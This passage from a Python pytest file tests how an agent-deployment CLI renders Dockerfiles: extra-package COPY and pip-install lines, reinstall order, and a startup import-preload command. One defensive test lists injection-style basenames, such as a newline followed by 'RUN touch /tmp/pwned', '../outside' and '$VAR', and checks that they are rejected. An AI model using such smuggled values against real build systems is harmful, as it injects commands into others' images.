    result = runner.invoke(
        cli_tools_click.main,
        ["deploy", target, "--python_version=3.12", str(agent_dir)],
        catch_exceptions=False,
    )

  assert result.exit_code == 0
  assert mock_deploy.call_args.kwargs["python_version"] == "3.12"


def test_extra_packages_pip_installs_installable_packages_and_wheels(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
    tmp_path: Path,
) -> None:
  """Installable extra_packages (pyproject.toml, setup.py, .whl) are pip-installed."""
  src_dir = agent_dir(False, False)
  build_dir = tmp_path / "build"

  schemas_dir = tmp_path / "libs" / "schemas"
  (schemas_dir / "agent_schemas").mkdir(parents=True)
  (schemas_dir / "pyproject.toml").write_text(
      '[project]\nname = "agent-schemas"\nversion = "0.1.0"\n'
  )
  (schemas_dir / "agent_schemas" / "__init__.py").write_text("SCHEMA = {}\n")

  wheel_file = tmp_path / "pkg.whl"
  wheel_file.write_bytes(b"fake-wheel-bytes")

  plain_dir = tmp_path / "common"
  plain_dir.mkdir()
  (plain_dir / "helper.py").write_text("VALUE = 1\n")

  def mock_subprocess_run(*args, **kwargs):
    del kwargs
    if args[0][0:2] == ["kubectl", "apply"]:
      return types.SimpleNamespace(stdout="service/gke-svc created")
    return None

  monkeypatch.setattr(subprocess, "run", mock_subprocess_run)
  monkeypatch.setattr(shutil, "rmtree", _Recorder())

  cli_deploy.to_gke(
      agent_folder=str(src_dir),
      project="gke-proj",
      region="us-east1",
      cluster_name="my-gke-cluster",
      service_name="gke-svc",
      app_name="agent",
      temp_folder=str(build_dir),
      port=9090,
      trace_to_cloud=False,
      otel_to_cloud=False,
      with_ui=False,
      log_level="debug",
      adk_version="1.2.0",
      extra_packages=[str(schemas_dir), str(wheel_file), str(plain_dir)],
  )

  dockerfile_content = (build_dir / "Dockerfile").read_text()
  assert (
      'COPY --chown=myuser:myuser "schemas/" "/tmp/extra_packages/schemas/"'
      in dockerfile_content
  )
  assert (
      'COPY --chown=myuser:myuser "pkg.whl" "/tmp/extra_packages/pkg.whl"'
      in dockerfile_content
  )
  assert (
      'COPY --chown=myuser:myuser "common/" "/app/common/"'
      in dockerfile_content
  )
  assert 'ENV PYTHONPATH="/app:$PYTHONPATH"' in dockerfile_content
  assert (
      'RUN ["pip", "install", "/tmp/extra_packages/schemas",'
      ' "/tmp/extra_packages/pkg.whl"]'
      in dockerfile_content
  )


def test_get_extra_packages_copy_pip_installs_setup_py_package(
    tmp_path: Path,
) -> None:
  """A staged directory with setup.py is installed without setting PYTHONPATH."""
  legacy_pkg = tmp_path / "legacy_pkg"
  legacy_pkg.mkdir()
  (legacy_pkg / "setup.py").write_text(
      "from setuptools import setup; setup()\n"
  )

  rendered = cli_deploy._get_extra_packages_copy(["legacy_pkg"], str(tmp_path))

  assert (
      'COPY --chown=myuser:myuser "legacy_pkg/"'
      ' "/tmp/extra_packages/legacy_pkg/"'
      in rendered
  )
  assert "PYTHONPATH" not in rendered
  assert 'RUN ["pip", "install", "/tmp/extra_packages/legacy_pkg"]' in rendered


@pytest.mark.parametrize(
    "build_file,build_content",
    [
        ("pyproject.toml", "[tool.ruff]\nline-length = 100\n"),
        ("setup.py", "from setuptools import setup; setup()\n"),
    ],
)
def test_get_extra_packages_copy_keeps_package_with_root_init_on_pythonpath(
    tmp_path: Path,
    build_file: str,
    build_content: str,
) -> None:
  """A package directory with root __init__.py stays on PYTHONPATH."""
  common_pkg = tmp_path / "common"
  common_pkg.mkdir()
  (common_pkg / "__init__.py").write_text("")
  (common_pkg / "helper.py").write_text("VALUE = 1\n")
  (common_pkg / "util.py").write_text("VALUE = 2\n")
  (common_pkg / build_file).write_text(build_content)

  rendered = cli_deploy._get_extra_packages_copy(["common"], str(tmp_path))

  assert 'COPY --chown=myuser:myuser "common/" "/app/common/"' in rendered
  assert 'ENV PYTHONPATH="/app:$PYTHONPATH"' in rendered
  assert "pip" not in rendered
  assert "/tmp/extra_packages" not in rendered


@pytest.mark.parametrize(
    "pyproject_content",
    [
        "[tool.ruff]\nline-length = 100\n",
        "",
        "[tool.ruff\nline-length = ",
    ],
    ids=["tool_settings_only", "empty", "unparsable"],
)
def test_get_extra_packages_copy_keeps_non_project_folder_on_pythonpath(
    tmp_path: Path,
    pyproject_content: str,
) -> None:
  """A folder of modules whose pyproject.toml is not a project stays in /app."""
  shared = tmp_path / "shared"
  shared.mkdir()
  (shared / "models.py").write_text("VALUE = 1\n")
  (shared / "utils.py").write_text("VALUE = 2\n")
  (shared / "pyproject.toml").write_text(pyproject_content)

  rendered = cli_deploy._get_extra_packages_copy(["shared"], str(tmp_path))

  assert 'COPY --chown=myuser:myuser "shared/" "/app/shared/"' in rendered
  assert 'ENV PYTHONPATH="/app:$PYTHONPATH"' in rendered
  assert "pip" not in rendered
  assert "/tmp/extra_packages" not in rendered
  assert not cli_deploy._get_extra_packages_reinstall(
      ["shared"], str(tmp_path), has_requirements=True
  )


@pytest.mark.parametrize(
    "pyproject_content",
    [
        '[project]\nname = "shared"\nversion = "0.1.0"\n',
        '[build-system]\nrequires = ["setuptools"]\n',
    ],
    ids=["project", "build_system"],
)
def test_get_extra_packages_copy_pip_installs_pyproject_project(
    tmp_path: Path,
    pyproject_content: str,
) -> None:
  """A pyproject.toml declaring a project or build system is pip-installed."""
  shared = tmp_path / "shared"
  (shared / "src" / "shared").mkdir(parents=True)
  (shared / "pyproject.toml").write_text(pyproject_content)

  rendered = cli_deploy._get_extra_packages_copy(["shared"], str(tmp_path))

  assert (
      'COPY --chown=myuser:myuser "shared/" "/tmp/extra_packages/shared/"'
      in rendered
  )
  assert "PYTHONPATH" not in rendered
  assert 'RUN ["pip", "install", "/tmp/extra_packages/shared"]' in rendered
  assert cli_deploy._get_extra_packages_reinstall(
      ["shared"], str(tmp_path), has_requirements=True
  ) == (
      'RUN ["pip", "install", "--force-reinstall", "--no-deps",'
      ' "/tmp/extra_packages/shared"]'
  )


@pytest.mark.parametrize(
    "archive_name",
    ["pkg-0.1.0.tar.gz", "pkg-0.1.0.tgz", "pkg-0.1.0.zip"],
)
def test_get_extra_packages_copy_pip_installs_source_archives(
    tmp_path: Path,
    archive_name: str,
) -> None:
  """Source distribution archives (.tar.gz, .tgz, .zip) are pip-installed."""
  (tmp_path / archive_name).write_bytes(b"fake-archive-bytes")

  rendered = cli_deploy._get_extra_packages_copy([archive_name], str(tmp_path))

  assert (
      f'COPY --chown=myuser:myuser "{archive_name}"'
      f' "/tmp/extra_packages/{archive_name}"'
      in rendered
  )
  assert "PYTHONPATH" not in rendered
  assert (
      f'RUN ["pip", "install", "/tmp/extra_packages/{archive_name}"]'
      in rendered
  )


@pytest.mark.parametrize(
    "unsafe_base",
    [
        'pkg"\nRUN touch /tmp/pwned',
        'pkg" "/tmp/evil',
        "../outside",
        "pkg with space",
        "pkg\twith\ttab",
        "pkg$VAR",
    ],
)
def test_get_extra_packages_copy_rejects_unsafe_basename(
    tmp_path: Path,
    unsafe_base: str,
) -> None:
  """Unsafe extra_packages basenames cannot break out of Dockerfile COPY."""
  with pytest.raises(click.ClickException):
    cli_deploy._get_extra_packages_copy([unsafe_base], str(tmp_path))


def test_get_extra_packages_reinstall_handles_requirements_and_wheels(
    tmp_path: Path,
) -> None:
  """Wheels reinstall; sdists and projects reinstall with requirements.txt."""
  (tmp_path / "google_genai-1.38.0-py3-none-any.whl").write_bytes(b"wheel")
  (tmp_path / "pkg-0.1.0.tar.gz").write_bytes(b"sdist")
  schemas = tmp_path / "schemas"
  (schemas / "agent_schemas").mkdir(parents=True)
  (schemas / "pyproject.toml").write_text(
      '[project]\nname = "agent-schemas"\nversion = "0.1.0"\n'
  )
  common = tmp_path / "common"
  common.mkdir()
  (common / "helper.py").write_text("VALUE = 1\n")

  staged = [
      "google_genai-1.38.0-py3-none-any.whl",
      "pkg-0.1.0.tar.gz",
      "schemas",
      "common",
  ]
  copy_rendered = cli_deploy._get_extra_packages_copy(staged, str(tmp_path))
  assert (
      'RUN ["pip", "install",'
      ' "/tmp/extra_packages/google_genai-1.38.0-py3-none-any.whl",'
      ' "/tmp/extra_packages/pkg-0.1.0.tar.gz",'
      ' "/tmp/extra_packages/schemas"]'
      in copy_rendered
  )
  assert "--force-reinstall" not in copy_rendered

  reinstall_no_reqs = cli_deploy._get_extra_packages_reinstall(
      staged, str(tmp_path), has_requirements=False
  )
  assert reinstall_no_reqs == (
      'RUN ["pip", "install", "--force-reinstall", "--no-deps",'
      ' "/tmp/extra_packages/google_genai-1.38.0-py3-none-any.whl"]'
  )

  reinstall_with_reqs = cli_deploy._get_extra_packages_reinstall(
      staged, str(tmp_path), has_requirements=True
  )
  assert reinstall_with_reqs == (
      'RUN ["pip", "install", "--force-reinstall", "--no-deps",'
      ' "/tmp/extra_packages/google_genai-1.38.0-py3-none-any.whl",'
      ' "/tmp/extra_packages/pkg-0.1.0.tar.gz",'
      ' "/tmp/extra_packages/schemas"]'
  )

  assert not cli_deploy._get_extra_packages_reinstall(
      ["common"], str(tmp_path), has_requirements=True
  )


def test_extra_packages_resolve_before_and_override_after_requirements(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
    tmp_path: Path,
) -> None:
  """extra_packages install before requirements.txt and reinstall afterward."""
  src_dir = agent_dir(True, False)
  wheel_file = tmp_path / "patched_pkg-1.0.0-py3-none-any.whl"
  wheel_file.write_bytes(b"fake-wheel-bytes")
  schemas_dir = tmp_path / "schemas"
  (schemas_dir / "agent_schemas").mkdir(parents=True)
  (schemas_dir / "pyproject.toml").write_text(
      '[project]\nname = "agent-schemas"\nversion = "0.1.0"\n'
  )

  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  captured: List[Dict[str, Any]] = []
  recording_agentplatform = _make_recording_agentplatform(captured)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )

  ae_tmp = src_dir.parent / "ae_tmp"
  cli_deploy.to_agent_engine(
      agent_folder=str(src_dir),
      temp_folder="ae_tmp",
      project="my-gcp-project",
      region="us-central1",
      adk_version="1.2.0",
      extra_packages=[str(wheel_file), str(schemas_dir)],
  )
  ae_dockerfile = (ae_tmp / "Dockerfile").read_text()

  def mock_subprocess_run(*args, **kwargs):
    del kwargs
    if args and args[0] and args[0][0:2] == ["kubectl", "apply"]:
      return types.SimpleNamespace(stdout="service/gke-svc created")
    return types.SimpleNamespace(stdout="")

  monkeypatch.setattr(subprocess, "run", mock_subprocess_run)

  cr_tmp = tmp_path / "cr_tmp"
  cli_deploy.run(
      agent_folder=str(src_dir),
      provider="cloud_run",
      project="my-gcp-project",
      region="us-central1",
      service_name="cr-svc",
      app_name="agent",
      temp_folder=str(cr_tmp),
      port=8080,
      trace_to_cloud=False,
      otel_to_cloud=False,
      with_ui=False,
      log_level="info",
      verbosity="info",
      adk_version="1.2.0",
      extra_packages=[str(wheel_file), str(schemas_dir)],
  )
  cr_dockerfile = (cr_tmp / "Dockerfile").read_text()

  gke_tmp = tmp_path / "gke_tmp"
  cli_deploy.to_gke(
      agent_folder=str(src_dir),
      project="my-gcp-project",
      region="us-central1",
      cluster_name="my-cluster",
      service_name="gke-svc",
      app_name="agent",
      temp_folder=str(gke_tmp),
      port=8080,
      trace_to_cloud=False,
      otel_to_cloud=False,
      with_ui=False,
      log_level="info",
      adk_version="1.2.0",
      extra_packages=[str(wheel_file), str(schemas_dir)],
  )
  gke_dockerfile = (gke_tmp / "Dockerfile").read_text()

  extra_install_line = (
      'RUN ["pip", "install",'
      ' "/tmp/extra_packages/patched_pkg-1.0.0-py3-none-any.whl",'
      ' "/tmp/extra_packages/schemas"]'
  )
  reqs_line = (
      'RUN ["pip", "install", "-r", "/app/agents/agent/requirements.txt"]'
  )
  extra_reinstall_line = (
      'RUN ["pip", "install", "--force-reinstall", "--no-deps",'
      ' "/tmp/extra_packages/patched_pkg-1.0.0-py3-none-any.whl",'
      ' "/tmp/extra_packages/schemas"]'
  )
  dev_server_remove_marker = "os.path.join(d, 'dev_server*')"
  for target_name, content in (
      ("agent_engine", ae_dockerfile),
      ("cloud_run", cr_dockerfile),
      ("gke", gke_dockerfile),
  ):
    assert extra_install_line in content, target_name
    assert reqs_line in content, target_name
    assert extra_reinstall_line in content, target_name
    assert dev_server_remove_marker in content, target_name
    assert (
        content.index(extra_install_line)
        < content.index(reqs_line)
        < content.index(extra_reinstall_line)
        < content.index(dev_server_remove_marker)
    ), target_name


_VALID_BASE_AGENT_EXPORT = (
    "from google.adk.agents.base_agent import BaseAgent\n"
    "root_agent = BaseAgent(name='test_agent')\n"
)
_VALID_WORKFLOW_NODE_EXPORT = (
    "from google.adk.workflow import node\n"
    "@node\n"
    "def step_node(text: str) -> str:\n"
    "  return text\n"
    "root_agent = step_node\n"
)
_VALID_APP_EXPORT = (
    "from google.adk.agents.base_agent import BaseAgent\n"
    "from google.adk.apps.app import App\n"
    "app = App(name='test_app', root_agent=BaseAgent(name='test_agent'))\n"
)


def _expected_preload_code(app_name: str) -> str:
  return (
      "import inspect\n"
      "import sys\n"
      "from google.adk.cli import fast_api\n"
      "_orig_get_fast_api_app = fast_api.get_fast_api_app\n"
      "def _get_fast_api_app(*args, **kwargs):\n"
      "  fast_api.get_fast_api_app = _orig_get_fast_api_app\n"
      "  _params = inspect.signature(_orig_get_fast_api_app).parameters\n"
      "  _supports_loader = (\n"
      '      "agent_loader" in _params\n'
      "      or any(\n"
      "          p.kind == inspect.Parameter.VAR_KEYWORD\n"
      "          for p in _params.values()\n"
      "      )\n"
      "  )\n"
      "  loader = None\n"
      "  if _supports_loader:\n"
      '    loader = kwargs.get("agent_loader")\n'
      '    if loader is None and "agents_dir" in kwargs:\n'
      "      try:\n"
      "        from google.adk.cli.utils.agent_loader import AgentLoader\n"
      "      except ImportError:\n"
      "        AgentLoader = None\n"
      "      loader_cls = (\n"
      "          fast_api.NestedAgentLoader\n"
      '          if kwargs.get("web") and hasattr(fast_api,'
      ' "NestedAgentLoader")\n'
      '          else getattr(fast_api, "AgentLoader", AgentLoader)\n'
      "      )\n"
      "      if loader_cls is not None:\n"
      '        loader = loader_cls(kwargs["agents_dir"])\n'
      '        kwargs["agent_loader"] = loader\n'
      "  app = _orig_get_fast_api_app(*args, **kwargs)\n"
      "  if loader is not None:\n"
      f'    loader.load_agent("{app_name}")\n'
      '  elif "agents_dir" in kwargs:\n'
      "    try:\n"
      "      from google.adk.cli.utils.agent_loader import AgentLoader\n"
      "    except ImportError:\n"
      "      pass\n"
      "    else:\n"
      f'      AgentLoader(kwargs["agents_dir"]).load_agent("{app_name}")\n'
      "  return app\n"
      "fast_api.get_fast_api_app = _get_fast_api_app\n"
      "from google.adk.cli.cli_tools_click import main\n"
      "sys.argv = sys.argv[1:]\n"
      "sys.exit(main())"
  )


def test_render_start_command_with_and_without_agent_import_check() -> None:
  """_render_start_command wraps CMD to preload on get_fast_api_app's AgentLoader when enabled."""
  start_args = [
      "adk",
      "api_server",
      "--port=8080",
      "--host=0.0.0.0",
      "--a2a",
      "/app/agents",
  ]
  rendered_default = _dockerfile_template._render_start_command(
      "my_agent", start_args
  )
  assert rendered_default.startswith("CMD ")
  assert json.loads(rendered_default[len("CMD ") :]) == start_args

  rendered_disabled = _dockerfile_template._render_start_command(
      "my_agent", start_args, validate_agent_import=False
  )
  assert rendered_disabled == rendered_default

  rendered_enabled = _dockerfile_template._render_start_command(
      "my_agent", start_args, validate_agent_import=True
  )
  assert rendered_enabled.startswith("CMD ")
  assert "execvpe" not in rendered_enabled
  argv = json.loads(rendered_enabled[len("CMD ") :])
  assert argv == [
      "python",
      "-c",
      _expected_preload_code("my_agent"),
      *start_args,
  ]

  with pytest.raises(click.ClickException):
    _dockerfile_template._render_start_command(
        'bad"agent', start_args, validate_agent_import=True
    )


def test_render_start_command_wrapper_unwraps_and_respects_custom_or_web_loader(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
  """The rendered get_fast_api_app wrapper restores the original function and honors custom or web loaders."""
  from google.adk.cli import fast_api

  rendered = _dockerfile_template._render_start_command(
      "my_agent",
      ["adk", "api_server", "/app/agents"],
      validate_agent_import=True,
  )
  code = json.loads(rendered[len("CMD ") :])[2]

  calls: List[Dict[str, Any]] = []
  sentinel_app = object()

  def _fake_orig(*args: Any, **kwargs: Any) -> Any:
    calls.append({"args": args, "kwargs": dict(kwargs)})
    return sentinel_app

  custom_loader = mock.MagicMock()
  monkeypatch.setattr(fast_api, "get_fast_api_app", _fake_orig)
  monkeypatch.setattr(sys, "argv", ["-c", "adk", "api_server", "/app/agents"])
  monkeypatch.setattr(
      "google.adk.cli.cli_tools_click.main",
      lambda: (
          fast_api.get_fast_api_app(
              agents_dir="/app/agents",
              agent_loader=custom_loader,
              web=False,
          )
          is sentinel_app
          and 0
      ),
  )

  with pytest.raises(SystemExit) as exc_info:
    exec(compile(code, "<cmd>", "exec"), {"__name__": "__main__"})

  assert exc_info.value.code == 0
  assert fast_api.get_fast_api_app is _fake_orig
  assert len(calls) == 1
  assert calls[0]["kwargs"]["agent_loader"] is custom_loader
  custom_loader.load_agent.assert_called_once_with("my_agent")

  nested_loader_instance = mock.MagicMock()
  nested_loader_cls = mock.MagicMock(return_value=nested_loader_instance)
  monkeypatch.setattr(
      fast_api, "NestedAgentLoader", nested_loader_cls, raising=False
  )
  monkeypatch.setattr(fast_api, "get_fast_api_app", _fake_orig)
  monkeypatch.setattr(sys, "argv", ["-c", "adk", "web", "/app/agents"])
  monkeypatch.setattr(
      "google.adk.cli.cli_tools_click.main",
      lambda: (
          fast_api.get_fast_api_app(agents_dir="/app/agents", web=True)
          is sentinel_app
          and 0
      ),
  )

  with pytest.raises(SystemExit) as web_exc:
    exec(compile(code, "<cmd>", "exec"), {"__name__": "__main__"})

  assert web_exc.value.code == 0
  assert fast_api.get_fast_api_app is _fake_orig
  nested_loader_cls.assert_called_once_with("/app/agents")
  nested_loader_instance.load_agent.assert_called_once_with("my_agent")


def test_render_start_command_wrapper_handles_legacy_signature_without_agent_loader(
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
) -> None:
  """Older get_fast_api_app without agent_loader does not fail TypeError and still catches broken imports."""
  from google.adk.cli import fast_api

  agents_root = tmp_path / "agents"
  good_dir = agents_root / "good_agent"
  good_dir.mkdir(parents=True)
  (good_dir / "__init__.py").write_text("")
  (good_dir / "agent.py").write_text(_VALID_BASE_AGENT_EXPORT)

  bad_dir = agents_root / "broken_agent"
  bad_dir.mkdir(parents=True)
  (bad_dir / "__init__.py").write_text("")
  (bad_dir / "agent.py").write_text("import nonexistent_legacy_dep_xyz\n")

  calls: List[Dict[str, Any]] = []
  sentinel_app = object()

  def _legacy_get_fast_api_app(*, agents_dir: str, web: bool = False) -> object:
    calls.append({"agents_dir": agents_dir, "web": web})
    return sentinel_app

  good_rendered = _dockerfile_template._render_start_command(
      "good_agent",
      ["adk", "api_server", str(agents_root)],
      validate_agent_import=True,
  )
  good_code = json.loads(good_rendered[len("CMD ") :])[2]

  monkeypatch.setattr(fast_api, "get_fast_api_app", _legacy_get_fast_api_app)
  monkeypatch.setattr(
      sys, "argv", ["-c", "adk", "api_server", str(agents_root)]
  )
  monkeypatch.setattr(
      "google.adk.cli.cli_tools_click.main",
      lambda: (
          fast_api.get_fast_api_app(agents_dir=str(agents_root), web=False)
          is sentinel_app
          and 0
      ),
  )

  with pytest.raises(SystemExit) as exc_info:
    exec(compile(good_code, "<cmd>", "exec"), {"__name__": "__main__"})

  assert exc_info.value.code == 0
  assert fast_api.get_fast_api_app is _legacy_get_fast_api_app
  assert calls == [{"agents_dir": str(agents_root), "web": False}]

  bad_rendered = _dockerfile_template._render_start_command(
      "broken_agent",
      ["adk", "api_server", str(agents_root)],
      validate_agent_import=True,
  )
  bad_code = json.loads(bad_rendered[len("CMD ") :])[2]
  monkeypatch.setattr(fast_api, "get_fast_api_app", _legacy_get_fast_api_app)
  monkeypatch.setattr(
      sys, "argv", ["-c", "adk", "api_server", str(agents_root)]
  )

  with pytest.raises(ModuleNotFoundError, match="nonexistent_legacy_dep_xyz"):
    exec(compile(bad_code, "<cmd>", "exec"), {"__name__": "__main__"})

  assert fast_api.get_fast_api_app is _legacy_get_fast_api_app


def test_render_start_command_wrapper_tolerates_missing_agent_loader_module(
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
) -> None:
  """Pre-1.3 ADK without agent_loader skips preload cleanly without ModuleNotFoundError."""
  from google.adk.cli import fast_api

  calls: List[Dict[str, Any]] = []
  sentinel_app = object()

  def _legacy_get_fast_api_app(*, agents_dir: str, web: bool = False) -> object:
    calls.append({"agents_dir": agents_dir, "web": web})
    return sentinel_app

  rendered = _dockerfile_template._render_start_command(
      "my_agent",
      ["adk", "api_server", str(tmp_path)],
      validate_agent_import=True,
  )
  code = json.loads(rendered[len("CMD ") :])[2]

  monkeypatch.setitem(sys.modules, "google.adk.cli.utils.agent_loader", None)
  monkeypatch.setattr(fast_api, "get_fast_api_app", _legacy_get_fast_api_app)
  monkeypatch.setattr(sys, "argv", ["-c", "adk", "api_server", str(tmp_path)])
  monkeypatch.setattr(
      "google.adk.cli.cli_tools_click.main",
      lambda: (
          fast_api.get_fast_api_app(agents_dir=str(tmp_path), web=False)
          is sentinel_app
          and 0
      ),
  )

  with pytest.raises(SystemExit) as exc_info:
    exec(compile(code, "<cmd>", "exec"), {"__name__": "__main__"})

  assert exc_info.value.code == 0
  assert fast_api.get_fast_api_app is _legacy_get_fast_api_app
  assert calls == [{"agents_dir": str(tmp_path), "web": False}]


def test_render_start_command_wrapper_intercepts_eager_cli_tools_click_import(
    tmp_path: Path,
) -> None:
  """Patching fast_api before importing cli_tools_click intercepts eager module-level imports."""
  import os

  rendered = _dockerfile_template._render_start_command(
      "my_agent",
      ["adk", "api_server", "/tmp/agents"],
      validate_agent_import=True,
  )
  code = json.loads(rendered[len("CMD ") :])[2]

  stub_root = tmp_path / "stub_pkg"
  cli_pkg = stub_root / "google" / "adk" / "cli"
  cli_pkg.mkdir(parents=True)
  (stub_root / "google" / "__init__.py").write_text("")
  (stub_root / "google" / "adk" / "__init__.py").write_text("")
  (cli_pkg / "__init__.py").write_text("")

  probe_path = tmp_path / "probe.json"
  (cli_pkg / "fast_api.py").write_text(
      "import json\n"
      "from pathlib import Path\n"
      f"_PROBE = Path({probe_path.as_posix()!r})\n"
      "def get_fast_api_app(*, agents_dir: str, web: bool = False):\n"
      "  data = json.loads(_PROBE.read_text()) if _PROBE.is_file() else {}\n"
      '  data["fast_api_kwargs"] = {"agents_dir": agents_dir, "web": web}\n'
      "  _PROBE.write_text(json.dumps(data))\n"
      '  return "app"\n'
  )
  (cli_pkg / "cli_tools_click.py").write_text(
      "from google.adk.cli.fast_api import get_fast_api_app\n"
      "def main() -> int:\n"
      '  get_fast_api_app(agents_dir="/tmp/agents", web=False)\n'
      "  return 0\n"
  )

  env = dict(os.environ)
  env["PYTHONPATH"] = str(stub_root)
  proc_no_loader = subprocess.run(
      [sys.executable, "-S", "-c", code, "adk", "api_server", "/tmp/agents"],
      capture_output=True,
      text=True,
      check=False,
      cwd=str(stub_root),
      env=env,
  )
  assert proc_no_loader.returncode == 0, proc_no_loader.stderr
  assert json.loads(probe_path.read_text()) == {
      "fast_api_kwargs": {"agents_dir": "/tmp/agents", "web": False}
  }

  probe_path.unlink()
  utils_pkg = cli_pkg / "utils"
  utils_pkg.mkdir()
  (utils_pkg / "__init__.py").write_text("")
  (utils_pkg / "agent_loader.py").write_text(
      "import json\nfrom pathlib import Path\n_PROBE ="
      f" Path({probe_path.as_posix()!r})\nclass AgentLoader:\n  def"
      " __init__(self, agents_dir: str) -> None:\n    self.agents_dir ="
      " agents_dir\n  def load_agent(self, app_name: str) -> None:\n    data ="
      " json.loads(_PROBE.read_text()) if _PROBE.is_file() else {}\n   "
      ' data["loaded"] = [self.agents_dir, app_name]\n   '
      " _PROBE.write_text(json.dumps(data))\n"
  )

  proc_with_loader = subprocess.run(
      [sys.executable, "-S", "-c", code, "adk", "api_server", "/tmp/agents"],
      capture_output=True,
      text=True,
      check=False,
      cwd=str(stub_root),
      env=env,
  )
  assert proc_with_loader.returncode == 0, proc_with_loader.stderr
  assert json.loads(probe_path.read_text()) == {
      "fast_api_kwargs": {"agents_dir": "/tmp/agents", "web": False},
      "loaded": ["/tmp/agents", "my_agent"],
  }


def test_to_agent_engine_dockerfile_includes_agent_import_check_when_enabled(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
) -> None:
  """to_agent_engine wraps CMD (and never RUN) with in-process AgentLoader preload when enabled."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  captured: List[Dict[str, Any]] = []
  recording_agentplatform = _make_recording_agentplatform(captured)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )
  src_dir = agent_dir(False, False)
  tmp_dir = src_dir.parent / "tmp"

  cli_deploy.to_agent_engine(
      agent_folder=str(src_dir),
      temp_folder="tmp",
      project="my-gcp-project",
      region="us-central1",
      adk_version="2.14.0",
      skip_agent_import_validation=False,
  )

  dockerfile_content = (tmp_dir / "Dockerfile").read_text()
  assert "execvpe" not in dockerfile_content
  run_lines_with_loader = [
      line
      for line in dockerfile_content.splitlines()
      if line.startswith("RUN ") and "AgentLoader" in line
  ]
  assert not run_lines_with_loader
  cmd_lines = [
      line
      for line in dockerfile_content.splitlines()
      if line.startswith("CMD [")
  ]
  assert len(cmd_lines) == 1
  cmd_argv = json.loads(cmd_lines[0][len("CMD ") :])
  assert cmd_argv[:2] == ["python", "-c"]
  assert cmd_argv[3] == "adk"
  assert cmd_argv[4] == "api_server"
  assert "--gemini_enterprise_app_name=agent" in cmd_argv
  assert cmd_argv[-1] == "/app/agents"
  expected_cmd = _dockerfile_template._render_start_command(
      "agent", cmd_argv[3:], validate_agent_import=True
  )
  assert cmd_lines[0] == expected_cmd
  assert dockerfile_content.index("EXPOSE 8080") < dockerfile_content.index(
      expected_cmd
  )


@pytest.mark.parametrize(
    "explicit_skip_kwargs",
    [
        {},
        {"skip_agent_import_validation": True},
    ],
)
def test_to_agent_engine_dockerfile_omits_agent_import_check_when_skipped(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
    recwarn: pytest.WarningsRecorder,
    explicit_skip_kwargs: Dict[str, Any],
) -> None:
  """to_agent_engine emits direct adk CMD by default for Python callers and when skip_agent_import_validation=True."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  captured: List[Dict[str, Any]] = []
  recording_agentplatform = _make_recording_agentplatform(captured)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )
  src_dir = agent_dir(False, False)
  tmp_dir = src_dir.parent / "tmp"

  cli_deploy.to_agent_engine(
      agent_folder=str(src_dir),
      temp_folder="tmp",
      project="my-gcp-project",
      region="us-central1",
      adk_version="2.14.0",
      **explicit_skip_kwargs,
  )

  dockerfile_content = (tmp_dir / "Dockerfile").read_text()
  assert "AgentLoader" not in dockerfile_content
  assert "load_agent" not in dockerfile_content
  assert "get_fast_api_app" not in dockerfile_content
  assert "execvpe" not in dockerfile_content
  cmd_lines = [
      line
      for line in dockerfile_content.splitlines()
      if line.startswith("CMD [")
  ]
  assert len(cmd_lines) == 1
  assert json.loads(cmd_lines[0][len("CMD ") :])[:2] == ["adk", "api_server"]
  assert not [
      w
      for w in recwarn.list
      if "skip-agent-import-validation" in str(w.message)
  ]


@pytest.mark.parametrize(
    "adk_version, skip_validation, expect_preload, expect_omit_warning",
    [
        ("1.2.0", False, False, True),
        ("1.24.0", False, False, True),
        ("1.24.0", True, False, False),
        ("2.0.0", False, True, False),
    ],
)
def test_to_agent_engine_gates_agent_import_check_by_adk_version(
    monkeypatch: pytest.MonkeyPatch,
    agent_dir: Callable[[bool, bool], Path],
    adk_version: str,
    skip_validation: bool,
    expect_preload: bool,
    expect_omit_warning: bool,
) -> None:
  """Startup import preload requires adk_version >= 2.0.0 when enabled."""
  monkeypatch.setattr(shutil, "rmtree", _Recorder())
  captured: List[Dict[str, Any]] = []
  recording_agentplatform = _make_recording_agentplatform(captured)
  monkeypatch.setitem(sys.modules, "agentplatform", recording_agentplatform)
  monkeypatch.setattr(
      "src.google.adk.dependencies._agentplatform.agentplatform",
      recording_agentplatform,
  )
  src_dir = agent_dir(False, False)
  tmp_dir = src_dir.parent / "tmp"

  with mock.patch("click.secho") as mocked_secho:
    cli_deploy.to_agent_engine(
        agent_folder=str(src_dir),
        temp_folder="tmp",
        project="my-gcp-project",
        region="us-central1",
        adk_version=adk_version,
        skip_agent_import_validation=skip_validation,
    )

  dockerfile_content = (tmp_dir / "Dockerfile").read_text()
  assert "--gemini_enterprise_app_name" not in dockerfile_content
  cmd_lines = [
      line
      for line in dockerfile_content.splitlines()
      if line.startswith("CMD [")
  ]
  assert len(cmd_lines) == 1
  cmd_argv = json.loads(cmd_lines[0][len("CMD ") :])
  if expect_preload:
    assert cmd_argv[:2] == ["python", "-c"]
    assert cmd_argv[2] == _expected_preload_code("agent")
    assert cmd_argv[3:5] == ["adk", "api_server"]
  else:
    assert "AgentLoader" not in dockerfile_content
    assert "get_fast_api_app" not in dockerfile_content
    assert cmd_argv[:2] == ["adk", "api_server"]

  expected_warning = (
      "Omitting startup agent import validation as it requires adk_version"
      f" 2.0.0 or later, and {adk_version} was requested"
  )
  matching_warnings = [
      call
      for call in mocked_secho.call_args_list
      if call.args and expected_warning in call.args[0]
